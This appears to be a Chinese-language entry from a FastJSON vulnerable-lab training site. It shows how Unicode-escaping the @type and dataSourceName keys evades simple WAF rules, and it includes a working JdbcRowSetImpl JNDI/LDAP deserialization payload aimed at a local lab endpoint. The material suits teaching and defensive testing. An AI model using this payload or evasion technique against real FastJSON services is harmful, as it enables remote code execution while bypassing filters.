---
id: waf-unicode
title: Unicode/Hex 编码绕过
category: WAF 绕过技巧
navLabel: Unicode/Hex 编码
navOrder: 26
learnOrder: 50
difficulty: 入门
affected: 原始场景
scenario: waf-unicode
businessEndpoint: /api/parse
businessField: prefs
summary: FastJSON 默认会对 Unicode 和 Hex 解码。将关键字段如 @type、dataSourceName 使用 Unicode 编码可绕过简单 WAF 规则。
source: 1.0.0
versions: all
---

# Unicode/Hex 编码绕过

## 概述
FastJSON 默认会对 Unicode 和 Hex 解码。将关键字段如 @type、dataSourceName 使用 Unicode 编码可绕过简单 WAF 规则。

## 场景信息
- 适用：所有版本
- 方式：Unicode 编码

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "\u0040\u0074\u0079\u0070\u0065":"com.sun.rowset.JdbcRowSetImpl",
  "\u0064\u0061\u0074\u0061\u0053\u006f\u0075\u0072\u0063\u0065\u004e\u0061\u006d\u0065":"ldap://127.0.0.1:1389/Exploit",
  "\u0061\u0075\u0074\u006f\u0043\u006f\u006d\u006d\u0069\u0074":true
}
```

## 说明
本篇由 1.0.0 原项目场景「Unicode/Hex 编码绕过」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`waf-unicode`
- 默认端点：`/api/parse`
